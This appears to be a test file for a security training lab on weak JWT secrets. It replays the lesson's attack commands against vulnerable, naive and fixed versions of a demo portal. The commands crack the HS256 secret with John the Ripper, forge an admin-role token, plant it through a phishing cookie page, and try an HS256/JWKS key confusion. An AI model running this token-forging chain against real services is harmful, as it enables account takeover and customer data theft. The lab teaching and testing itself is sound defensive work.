import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, closeTraceCursors, demoFences, getPage, inAttacker, portalBase, resetA02Portal } from "./helpers.ts";

// jwt-weak-secret: the token API signs HS256 under a guessable secret. Vulnerable: nordvik2021, which John finds
// in a wordlist from Anna's own token; Naive: your-256-bit-secret (jwt.io's sample), in the same wordlist; Fixed:
// ES256 under a key pair made at start, so jwt.py john has nothing to crack. Every attack is the lesson's own
// fences, replayed in one shell per part (so $T carries over, as in the terminal).

const ID = "jwt-weak-secret";
const LESSON = "A02/jwt/weak-secret.md";
type Mode = "vulnerable" | "naive" | "fixed";
const ANNA = { user: "anna.berg", secret: "midsommar-pole-7" }; // secret-scan:allow
const COOKIE = "nordvik_try_token";
const REFUSED = '{"error":"invalid token"}';
const TOKEN = (mode: Mode) => `T=$(curl -s -d username=anna.berg -d password=midsommar-pole-7 http://10.68.0.12:3000/v/${ID}/${mode}/api/v2/token | cut -d'"' -f4) && /opt/tools/jwt.py john "$T" > ~/${ID}-${mode}.txt`;
const JOHN = (mode: Mode) => `OMP_NUM_THREADS=1 john --format=HMAC-SHA256 --wordlist=/opt/wordlists/a02-jwt-secrets.txt --pot=~/${ID}-${mode}.pot ~/${ID}-${mode}.txt`;
const SIGN = (secret: string, mode: Mode) => `/opt/tools/jwt.py sign --secret ${secret} --from "$T" role=admin | /opt/tools/use-cookie.py ${ID}/${mode}`;

beforeEach(async () => {
  await resetA02Portal();
  await inAttacker([`rm -f ~/${ID}-*.pot ~/${ID}-*.txt`]);
});
afterEach(() => closeTraceCursors());

const api = (mode: Mode, path: string, bearer?: string) =>
  fetch(`${portalBase(ID, mode)}/api/v2/${path}`, { headers: bearer === undefined ? {} : { authorization: `Bearer ${bearer}` } }).then(async (r) => ({ status: r.status, text: await r.text() }));
const attacker = async (...lines: string[]) => {
  const r = await inAttacker(lines);
  return { code: r.code, out: r.stdout.trim(), err: r.stderr.trim() };
};
const header = (t: string) => JSON.parse(Buffer.from(t.split(".")[0]!, "base64url").toString()) as { alg: string };

/** The Victim pane's side: the attacker's page sets the stashed token and the console it lands on holds it. */
async function land(mode: Mode): Promise<string> {
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/${mode}`, { redirect: "manual" });
  assert.equal(page.status, 303);
  const set = page.headers.getSetCookie()[0]!;
  assert.match(set, new RegExp(`^${COOKIE}=[A-Za-z0-9_.-]+; Path=/v/${ID}/${mode}/; HttpOnly; SameSite=Lax$`));
  assert.equal(page.headers.get("location"), `${ORIGINS.portal}/v/${ID}/${mode}/api`);
  const value = set.split(";")[0]!.slice(COOKIE.length + 1);
  const console = await getPage(page.headers.get("location")!, `${COOKIE}=${value}`);
  assert.equal(console.status, 200);
  assert.ok(console.text.includes(`name="token"`) && console.text.includes(value), "the token is in the console's named field");
  return value;
}
const customers = (text: string) => (JSON.parse(text) as { customers: Array<{ username: string }> }).customers.map((c) => c.username);

test("the lesson's fences are the ones these tests replay", async () => {
  assert.deepEqual(await demoFences(LESSON), [
    TOKEN("vulnerable"), JOHN("vulnerable"), SIGN("nordvik2021", "vulnerable"),
    TOKEN("naive"), SIGN("nordvik2021", "naive"), JOHN("naive"), SIGN("your-256-bit-secret", "naive"),
    TOKEN("fixed"), SIGN("your-256-bit-secret", "fixed"),
  ]);
  assert.deepEqual(await demoFences(LESSON, "victim"), []);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), Array(4).fill(`phish/use-cookie-${ID}`));
});

test("vulnerable: John finds nordvik2021 from Anna's own token, and the forged admin token lists the customers", async () => {
  const john = await attacker(TOKEN("vulnerable"), JOHN("vulnerable"), `john --show --format=HMAC-SHA256 --pot=~/${ID}-vulnerable.pot ~/${ID}-vulnerable.txt`);
  assert.equal(john.code, 0, john.err);
  assert.match(john.out + john.err, /nordvik2021/);
  const run = await attacker(TOKEN("vulnerable"), SIGN("nordvik2021", "vulnerable"));
  assert.equal(run.code, 0, run.err);
  const t = await land("vulnerable");
  assert.equal(header(t).alg, "HS256");
  const claims = JSON.parse(Buffer.from(t.split(".")[1]!, "base64url").toString()) as { sub: string; role: string };
  assert.deepEqual([claims.sub, claims.role], ["anna.berg", "admin"]);
  const list = await api("vulnerable", "admin/customers", t);
  assert.equal(list.status, 200, list.text);
  assert.equal(customers(list.text).length, 5);
  assert.match(list.text, /erik\.lund@nordvik\.example/);
});

test("naive: the nordvik2021 token is refused, John finds your-256-bit-secret, and that secret opens the customer table", async () => {
  const plain = await attacker(TOKEN("naive"), SIGN("nordvik2021", "naive"));
  assert.equal(plain.code, 0, plain.err);
  const refused = await api("naive", "admin/customers", await land("naive"));
  assert.equal(refused.status, 401);
  assert.equal(refused.text, REFUSED);
  const john = await attacker(TOKEN("naive"), JOHN("naive"), `john --show --format=HMAC-SHA256 --pot=~/${ID}-naive.pot ~/${ID}-naive.txt`);
  assert.match(john.out + john.err, /your-256-bit-secret/);
  assert.doesNotMatch(john.out, /nordvik2021/);
  const run = await attacker(TOKEN("naive"), SIGN("your-256-bit-secret", "naive"));
  assert.equal(run.code, 0, run.err);
  const list = await api("naive", "admin/customers", await land("naive"));
  assert.equal(list.status, 200, list.text);
  assert.equal(customers(list.text).length, 5);
});

test("vulnerable's cracked secret does not open naive, and naive's does not open vulnerable (separate secrets)", async () => {
  const [v, n] = await Promise.all([
    attacker(TOKEN("vulnerable"), "/opt/tools/jwt.py sign --secret your-256-bit-secret --from \"$T\" role=admin"),
    attacker(TOKEN("naive"), "/opt/tools/jwt.py sign --secret nordvik2021 --from \"$T\" role=admin"),
  ]);
  assert.equal((await api("vulnerable", "admin/customers", v.out)).status, 401);
  assert.equal((await api("naive", "admin/customers", n.out)).status, 401);
});

test("fixed: jwt.py john says the token is ES256, both forged HS256 tokens and one signed with the JWKS text are refused", async () => {
  const john = await attacker(TOKEN("fixed"));
  assert.notEqual(john.code, 0);
  assert.match(john.err, /This token is ES256: there is no shared secret to crack\./);
  for (const secret of ["nordvik2021", "your-256-bit-secret"]) {
    const t = (await attacker(TOKEN("fixed") + "; true", `/opt/tools/jwt.py sign --secret ${secret} --from "$T" role=admin`)).out;
    const r = await api("fixed", "admin/customers", t);
    assert.equal(r.status, 401, secret);
    assert.equal(r.text, REFUSED, secret);
  }
  const run = await attacker(TOKEN("fixed") + "; true", SIGN("your-256-bit-secret", "fixed"));
  assert.equal(run.code, 0, run.err);
  assert.equal((await api("fixed", "admin/customers", await land("fixed"))).text, REFUSED, "the console's call is refused too");
  const jwks = await fetch(`${portalBase(ID, "fixed")}/api/v2/jwks.json`);
  assert.equal(jwks.status, 200);
  const text = await jwks.text();
  assert.doesNotMatch(text, /"d":/);
  const confused = await attacker(`T=$(curl -s -d username=anna.berg -d password=midsommar-pole-7 http://10.68.0.12:3000/v/${ID}/fixed/api/v2/token | cut -d'"' -f4)`, `/opt/tools/jwt.py sign --secret '${text}' --from "$T" role=admin`);
  assert.equal((await api("fixed", "admin/customers", confused.out)).status, 401, "HS256 under the JWKS text");
  for (const mode of ["vulnerable", "naive"] as const) assert.equal((await fetch(`${portalBase(ID, mode)}/api/v2/jwks.json`)).status, 404, `${mode} publishes no key`);
});

test("fixed: Anna's own ES256 token lists her invoices and is refused on the admin route with 403", async () => {
  const r = await fetch(`${portalBase(ID, "fixed")}/api/v2/token`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ username: ANNA.user, password: ANNA.secret }) });
  assert.equal(r.status, 200);
  const t = ((await r.json()) as { token: string }).token;
  assert.equal(header(t).alg, "ES256");
  const mine = await api("fixed", "invoices", t);
  assert.equal(mine.status, 200, mine.text);
  assert.match(mine.text, /NV-2021-0192/);
  const admin = await api("fixed", "admin/customers", t);
  assert.equal(admin.status, 403);
  assert.equal(admin.text, '{"error":"admins only"}');
});

test("a 10 KB token is refused in every mode (400 at the gateway, 401 from the portal itself)", async () => {
  const big = `${Buffer.from('{"alg":"HS256","typ":"JWT"}').toString("base64url")}.e30.${"A".repeat(10_000)}`;
  for (const mode of ["vulnerable", "naive", "fixed"] as const) {
    assert.equal((await api(mode, "invoices", big)).status, 400, `${mode}: the gateway refuses the long header line`);
    const r = await attacker(`curl -s -w ' %{http_code}' -H "Authorization: Bearer ${big}" http://10.68.0.12:3000/v/${ID}/${mode}/api/v2/invoices`);
    assert.equal(r.out, `${REFUSED} 401`, mode);
  }
});

test("every mode answers 401 to junk tokens, never 500", async () => {
  for (const mode of ["vulnerable", "naive", "fixed"] as const) {
    for (const t of ["a.b.c", "...", "a.b", "a.b.c.d", `${Buffer.from("not json").toString("base64url")}.e30.`]) {
      const r = await api(mode, "invoices", t);
      assert.equal(r.status, 401, `${mode}: ${t}`);
      assert.equal(r.text, REFUSED);
    }
  }
});
